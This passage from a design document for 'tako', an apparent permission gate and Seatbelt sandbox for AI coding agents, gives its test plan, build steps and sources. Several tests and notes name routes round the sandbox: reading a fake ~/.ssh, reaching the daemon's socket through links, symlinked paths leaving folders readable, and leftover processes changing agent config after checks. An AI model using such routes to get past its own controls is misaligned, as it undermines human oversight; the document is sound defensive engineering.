    - **Unit, rules:** table tests for every rule type, bad rules, and the path bases. Scope merge: a repo allow can't lift a global deny. Every row of the [shell table](#shell-commands), plus wrappers, quotes, each of git's options, and each construct the splitter gives up on.
    - **Unit, requests:** JSON fixtures of real requests from both shipped adapters, read through their `requests`. A request with no match is unknown.
    - **Unit, gate:** each mode, for a session and a bot. Option IDs by `kind`, with and without `reject_once`. A bot never gets `Ask`. A refusal names its rule.
    - **Unit, trust:** hashes, the digest, each state, a symlink out of the repo with a new target, a changed link on its way, or no target, a symlink to a folder in the repo, a link loop, the 10,000 limit, a FIFO, a file over 1 MiB that changes, the 1 GiB limit, the diff. Each profile's `repo_config` files, named by agent, and a change in one.
    - **Unit, Keychain values:** `fill` with the [memory secret store](0004-tests.md#memory-secret-store): global file, repo file, a symlink from the home to a repo, a missing secret.
    - **Unit, sandbox:** the policy for a Claude Code bot and a `use_own` bot, with `protect` and `except`. The rendered profile against a golden file. A path with `"`, `)`, and `.` stays a parameter. The wrapped command of a `use_own` bot's stdio server. A watched key that changed pauses the bot. A profile with no `sandbox.on` and `Missing` refuses the bot.
    - **Socket:** the [fake agent](0004-tests.md#fake-agent) sends `ask_permission` with `kind: execute` and `rawInput.command`, through a fake profile with `requests`. `npm test` gets `allow_once` with no `permission.asked`. `git push` gets `reject_once`. `cargo fmt` gets `permission.asked`. **Always allow** writes the rule to `settings.yaml` and to `.tako/permissions.yaml` in a temp repo. A temp repo with a stdio server: `session/new` holds no servers until `repo_trust.set`. A changed file sends `repo_trust.asked` with a diff. A temp repo with only `.claude/settings.json` in the fake profile's `repo_config`: the prompt, `untrusted` until trust, and a change asks again. The same with each shipped profile's `untrusted`: Claude Code's `_meta` and Codex's `CODEX_CONFIG` reach the fake agent until trust, and not after. A temp repo with `.claude/skills` linked to `../.agents/skills`: a change to a skill asks again. A temp repo with a script in `.claude/hooks/`, and Claude Code's shipped `repo_config`: the prompt shows the script, and a change asks again. A temp repo with no config: no prompt and no `untrusted`.
    - **The fake agent needs** an `expect: session/new` that checks `mcpServers` and `_meta`, and an `ask_permission` with its own `options`. Add each when its test comes.
    - **Real Mac,** as ignored tests in `make test-mac`: `sandbox-exec` with the rendered profile on a temp home: a read of a fake `~/.ssh` fails, a write outside the worktree fails, `sandbox_apply` inside a second sandbox gives the fallback. A connection to a socket at `takod`'s path fails, by its own name, through a link, through `/System/Volumes/Data`, and with another `TAKO_HOME`. Another local socket and a local port still work. A read or a write of another terminal's file, `/dev/ttys*`, fails. These need a Mac outside any other sandbox, so they don't run from an agent ([ADR 0014](../adrs/0014-trust-sandbox.md#release-check)). GitHub's `macos-15` runner isn't inside another sandbox, so `sandbox-exec` may work there `[AI INFERRED]`. Try these tests in CI once. If they pass, move them into CI.
    - **Real agents:** `make test-agents` adds one deny rule through `deny` in Full access on Claude Code, and one request answered from rules on each shipped agent. ADR 0014's release check covers each profile in tako's sandbox.

## Plan

Each step ships on its own and leaves tako working.

1. **Rules.** Parse, compile, and merge the global and shipped scopes, with `permissions.drop`. The shell splitter. `permission_rule.list` and `tako check` for rules. The gate doesn't use them yet.
2. **Gate from rules.** The request reader with ACP's own fields, then the profile's `requests`, with the values for both shipped profiles. ADR 0003's schema already has the field. The gate answers from rules in every mode. Until here, every prompt went to you.
3. **Always allow.** tako's buttons in the app, `permission_rule.add` and `remove` for the global scope, and the gate run again on open requests.
4. **Deny hand-off.** The expanded deny list in the start plan, in every mode, and the warnings on the mode picker.
5. **Repo trust.** Hashes, `trust.yaml`, `trusted/`, the prompt, the diff, and the watcher. Repo rules, MCP servers, arms, and loops turn on only after trust. Repo scope for **Always allow**. The profile's `untrusted` in the start plan.
6. **Keychain values.** `fill` before each agent session start, and the server row errors.
7. **Bots: unattended answer.** `unattended`, the refusal list, the bot scope, and the shipped `run(git commit *)` for bots. Needs the bot runner.
8. **Sandbox.** The `Sandbox` trait, the Seatbelt backend, `check`, `sandbox.check`, the policy with `protect` and `except`, the wrap, the fallback, and the refusal with no sandbox at all. Needs the bot runner. First, a spike checks Claude Code's memory folder name.
9. **Watched agent config.** The check before and after each bot run, and the pause with the diff.
10. **`use_own` bots.** No wrap, the agent's sandbox on, every request through the gate, and each stdio MCP server tako sends wrapped in `sandbox-exec`.
11. **The arm's worktree.** The worktree's record, `trusted-before.yaml`, the check at each start, and the prompt for an arm. Then the check in `arm.attach`, with **Open in terminal** and `tako attach`.

**What #29 built.** The bot runner doesn't exist yet, so steps 8 to 10 are a library with tests, and nothing calls it so far:

- Built: the `Sandbox` trait and the Seatbelt backend with `check`, the policy with `protect` and `except`, the wrap of a start plan and of a stdio MCP server, the fallback table, the watched values and their changes, the scripts the agent's settings name, `protect` in the profile, and `sandbox.on` for every arm. `make test-mac` runs `sandbox-exec` on a fake home.
- Left for the bots work: `check` when `takod` starts, `sandbox.check`, the wrap in the bot runner, the MCP server wrap in `mcp/deliver.rs` once it knows a bot, the second start after a fallback, the pause with the diff, the bot scope with `run(git commit *)`, and `takod`'s commit for bots.
- The runner must pass real paths, made with `canonicalize`, and create the bot's `tmp/`. A path through a link, like a `TAKO_HOME` link, doesn't match, so a hidden folder would stay readable.
- An MCP relay inside a bot can't call `mcp_server.report_sign_in`, since it can't reach `takod`. It ignores that. The runner must learn another way that a bot's server needs sign-in.
- The runner must stop every process the bot started before it reads the watched values again. A process left running could change `~/.claude.json` after the check.

The network proxy gets its own ADR and plan.

## Sources

Read on 2026-12-19.

- ACP schema 1.25.0, `RequestPermissionRequest`, `ToolCallUpdate`, `ToolKind`, `PermissionOptionKind`: https://docs.rs/agent-client-protocol-schema/1.25.0
- claude-agent-acp v0.118.1, `src/permissions/presentation.ts` and `src/tool-calls/renderer.ts`: what a permission request holds: https://github.com/agentclientprotocol/claude-agent-acp/tree/v0.118.1
- codex-acp v2.16.1, `src/tool-calls/reporters/CommandReporter.ts`, `McpToolReporter.ts`, and `src/app-server/v2/CommandExecutionRequestApprovalParams.ts`: https://github.com/agentclientprotocol/codex-acp/tree/v2.16.1
- Git 2.52.0, `handle_options` in `git.c`: https://github.com/git/git/blob/v2.52.0/git.c
- Claude Code permissions: wildcards, what a Bash rule doesn't match, read on 2026-12-21: https://code.claude.com/docs/en/permissions#bash-rule-limits
- Claude Code permissions: compound commands, wrappers, deny then ask then allow, what Manual mode asks about: https://code.claude.com/docs/en/permissions
- Claude Code Bash sandboxing: what runs outside the sandbox: https://code.claude.com/docs/en/sandboxing
- Claude Code sandboxing reference: the network proxy, git data written inside the sandbox: https://code.claude.com/docs/en/sandbox-reference
- Anthropic sandbox runtime, the proxy outside Seatbelt: https://github.com/anthropics/sandbox-runtime
- `globset`: https://docs.rs/globset
- JSON Pointer, RFC 6901: https://www.rfc-editor.org/rfc/rfc6901
- The sandbox spike and its open points: [ADR 0014 › Spike results](../adrs/0014-trust-sandbox.md#spike-results)
- Claude Code worktrees, which config comes from the worktree and which from the main checkout, read on 2026-12-22: https://code.claude.com/docs/en/worktrees#what-worktrees-share-with-the-main-checkout
- Codex rust-v0.178.0, `codex-rs/config/src/loader/mod.rs`, the order it looks up a project's trust, read on 2026-12-22: https://github.com/openai/codex/blob/rust-v0.178.0/codex-rs/config/src/loader/mod.rs
- The fake agent: [TDD 0004 › Fake agent](0004-tests.md#fake-agent), and `crates/testkit/src/fake_agent/`
